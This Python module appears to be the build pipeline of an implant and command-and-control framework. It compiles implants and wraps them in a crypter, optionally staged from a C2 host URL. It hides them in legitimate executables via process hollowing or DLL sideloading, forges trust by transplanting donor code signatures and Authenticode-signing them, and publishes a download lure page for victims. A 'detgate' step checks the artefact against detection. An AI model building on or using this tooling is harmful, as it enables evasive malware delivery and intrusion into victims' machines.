import re
import secrets
import shutil
import subprocess
from pathlib import Path

from jinja2 import UndefinedError

from .compiler import compile_source, generate_sideload_source, generate_source
from .macos_compiler import compile_macos, generate_macos_source
from .constants import APK_DONOR_DIR, DONOR_DIR, ICON_DIR, TROJAN_DIR, get_output_dir
from .crypter import _wrap_with_crypter, _wrap_with_staged_crypter
from .hollowing import build_hollowing_wrapper
from .pe_utils import _extract_signature, _zero_pe_timestamp, _transplant_signature, analyze_pe_imports


def has_osslsigncode() -> bool:
    return bool(shutil.which("osslsigncode"))


def _authenticode_sign(binary: Path, build_dir: Path) -> tuple[bool, str]:
    """Sign a Windows PE binary using osslsigncode. Returns (signed, message)."""
    from ..server_config import get as _cfg_get
    if not _cfg_get("codesign_enabled"):
        return False, "codesign disabled"
    pfx_path = _cfg_get("codesign_pfx_path", "")
    pfx_pass = _cfg_get("codesign_pfx_password", "")
    ts_url   = _cfg_get("codesign_timestamp_url", "http://timestamp.digicert.com")
    if not pfx_path or not Path(pfx_path).exists():
        return False, "PFX file not found"

    # Sign into a temp file then replace
    signed_path = build_dir / ("_signed_" + binary.name)
    cmd = ["osslsigncode", "sign",
           "-pkcs12", pfx_path,
           "-ts", ts_url,
           "-in",  str(binary),
           "-out", str(signed_path)]
    if pfx_pass:
        cmd += ["-pass", pfx_pass]

    try:
        r = subprocess.run(cmd, capture_output=True, text=True, timeout=60)
        if r.returncode == 0 and signed_path.exists():
            binary.unlink(missing_ok=True)
            signed_path.rename(binary)
            return True, "ok"
        else:
            signed_path.unlink(missing_ok=True)
            return False, (r.stderr or r.stdout).strip()[:400]
    except Exception as e:
        signed_path.unlink(missing_ok=True)
        return False, str(e)


def _write_lure(build_dir, config: dict, binary, result: dict) -> None:
    """Write the download lure page and its delivery token.

    ``/dl/<token>`` resolves the token by reading ``lure_token.txt`` from every
    build directory, so it keeps working after a restart. Only Windows builds
    get a page: the download route serves ``.exe``/``.dll``/``.bin`` files.
    """
    if binary.suffix.lower() not in (".exe", ".dll", ".bin"):
        return
    if config.get("lure_page") is False:
        return
    from .lure import generate_lure_page

    token = secrets.token_urlsafe(16)
    generate_lure_page(build_dir, config, binary, token)
    (build_dir / "lure_token.txt").write_text(token, encoding="utf-8")
    result["lure_url"] = f"/dl/{token}"


def build(config: dict) -> dict:
    """Main build orchestrator: source generation → compile → crypter/hollowing → lure page."""
    result = {"status": "error", "build_id": None, "binary": None, "errors": []}

    try:
        if config.get("transport") == "http" and not config.get("http_auth_token"):
            config["http_auth_token"] = secrets.token_urlsafe(24)

        target_os = (config.get("target") or {}).get("os", "windows")

        if target_os == "macos":
            # ── macOS path: osxcross compile + optional lipo/app/dmg ──────────
            build_dir = generate_macos_source(config)
            result["build_id"] = build_dir.name
            result["build_dir"] = str(build_dir)
            result["status"] = "generated"

            binary = compile_macos(build_dir, config)
            if binary is None:
                err_log = build_dir / "compile_error.log"
                if err_log.exists():
                    result["errors"].append(err_log.read_text())
                else:
                    result["errors"].append("macOS compilation failed (no error log)")
                return result

            result["binary"] = str(binary)
            result["binary_size"] = binary.stat().st_size
            result["status"] = "success"
            return result

        trojan = config.get("trojan", {}) or {}
        if trojan.get("technique") == "sideload" and trojan.get("proxy_dll") and trojan.get("proxy_exports"):
            build_dir = generate_sideload_source(
                config,
                proxy_dll_name=trojan["proxy_dll"],
                proxy_exports=trojan["proxy_exports"],
            )
        else:
            build_dir = generate_source(config)
        result["build_id"] = build_dir.name
        result["build_dir"] = str(build_dir)
        result["status"] = "generated"

        binary = compile_source(build_dir, config)
        if binary is None:
            err_log = build_dir / "compile_error.log"
            if err_log.exists():
                result["errors"].append(err_log.read_text())
            else:
                result["errors"].append("Compilation failed (no error log)")
            return result

        result["status"] = "compiled"

        # Save pre-crypter copy — hollowing needs the raw PE, not the crypter-wrapped one
        raw_binary = build_dir / "raw_implant.bak"
        shutil.copy2(str(binary), str(raw_binary))

        obf = config.get("obfuscation", {}) or {}
        if obf.get("pe_crypter") and config.get("target", {}).get("os") == "windows":
            original_size = binary.stat().st_size
            crypter_opts = obf.get("pe_crypter_opts", {}) or {}
            use_staged = bool(crypter_opts.get("staged", False))

            if use_staged:
                c2_host = config.get("c2_host", "127.0.0.1")
                c2_port = int(config.get("http_port", 8443))
                crypted, token, stage_hdr, ct_bytes, stage_key = _wrap_with_staged_crypter(
                    binary, build_dir, config, c2_host, c2_port)
                if crypted is None:
                    err_log = build_dir / "crypter_zigcc_error.log"
                    if err_log.exists():
                        result["errors"].append(err_log.read_text())
                    else:
                        result["errors"].append("Staged crypter build failed")
                    return result
                from ..staging import register_stage
                info = register_stage(token, stage_hdr, ct_bytes, stage_key,
                                      meta={"build_id": build_dir.name,
                                            "implant_size": binary.stat().st_size})
                result["staged_payload_token"]   = token
                result["staged_payload_file_id"] = info["file_id"]
                result["staged_payload_sha256"]  = info["sha256"]
                _scheme = "https" if c2_port in (443, 8443) else "http"
                _port_sfx = f":{c2_port}" if c2_port not in (80, 443) else ""
                result["staged_payload_url"] = f"{_scheme}://{c2_host}{_port_sfx}/st/{token}"
                # Detection gate on the artefact the stage will carry.
                try:
                    from .. import detgate
                    verdict = detgate.scan_file(binary)
                    detgate.record(token, verdict)
                    result["detgate"] = verdict
                    result["staged_payload_blocked"] = detgate.is_blocked(token)
                except Exception as exc:
                    result["detgate_error"] = str(exc)[:200]
            else:
                crypted = _wrap_with_crypter(binary, build_dir, config)
                if crypted is None:
                    err_log = build_dir / "crypter_error.log"
                    if err_log.exists():
                        result["errors"].append(err_log.read_text())
                    else:
                        result["errors"].append("Crypter wrapping failed")
                    return result

            final_path = build_dir / binary.name
            binary.unlink(missing_ok=True)
            shutil.move(str(crypted), str(final_path))
            binary = final_path
            result["status"] = "crypted"
            result["original_size"] = original_size
            # Remove any covirt intermediate files left behind by a failed CoVirt run
            for _lf in list(build_dir.iterdir()):
                if _lf.is_file() and "covirt" in _lf.stem.lower() and _lf != binary:
                    _lf.unlink(missing_ok=True)

            if binary.exists():
                _zero_pe_timestamp(binary)
            disguise = config.get("disguise") or {}
            donor_id = disguise.get("signature_donor", "")
            if donor_id and binary.exists():
                donor_path = DONOR_DIR / donor_id
                sig_path = DONOR_DIR / (donor_id + ".sig")
                if sig_path.exists():
                    sig_data = sig_path.read_bytes()
                elif donor_path.exists():
                    sig_data = _extract_signature(donor_path)
                else:
                    sig_data = None
                if sig_data:
                    _transplant_signature(binary, sig_data)

        if trojan.get("technique") == "hollowing" and trojan.get("legit_exe_id"):
            legit_path = TROJAN_DIR / trojan["legit_exe_id"]
            if legit_path.exists():
                wrapper = build_hollowing_wrapper(legit_path, raw_binary, config)
                if wrapper is None:
                    err_log = build_dir / "hollowing_error.log"
                    if err_log.exists():
                        result["errors"].append(err_log.read_text())
                    else:
                        result["errors"].append("Hollowing wrapper build failed")
                    return result
                legit_name = trojan.get("legit_exe_name", legit_path.stem)
                safe_name = re.sub(r'[^A-Za-z0-9._\-]', '_', legit_name)[:80]
                if not safe_name.lower().endswith('.exe'):
                    safe_name += '.exe'
                final_path = build_dir / safe_name
                binary.unlink(missing_ok=True)
                shutil.move(str(wrapper), str(final_path))
                binary = final_path

        # ── Authenticode signing (Windows PE only, not shellcode/bin) ──────────
        target_os = (config.get("target") or {}).get("os", "windows")
        output_format = (config.get("execution") or {}).get("output_format", "exe")
        if target_os == "windows" and output_format != "shellcode" and binary.suffix != ".bin":
            signed, sign_msg = _authenticode_sign(binary, build_dir)
            result["codesigned"] = signed
            result["codesign_msg"] = sign_msg
            if signed:
                result["binary_size"] = binary.stat().st_size

        # Final gate: nothing is reported as a success unless a usable file is on
        # disk. Post-processing steps (crypter, signing, hollowing) can fail and
        # leave an empty or missing artifact.
        if not binary.exists() or binary.stat().st_size < 64:
            result["errors"].append(
                f"Final artifact is missing or empty: {binary.name}")
            return result

        result["binary"] = str(binary)
        result["binary_size"] = binary.stat().st_size
        result["status"] = "success"

        _write_lure(build_dir, config, binary, result)

    except UndefinedError as e:
        result["errors"].append(
            "Template error: a template asked for a value that the build config "
            f"does not contain ({e}). This is a template/context mismatch, not a "
            "compiler problem.")
    except Exception as e:
        result["errors"].append(str(e))

    return result
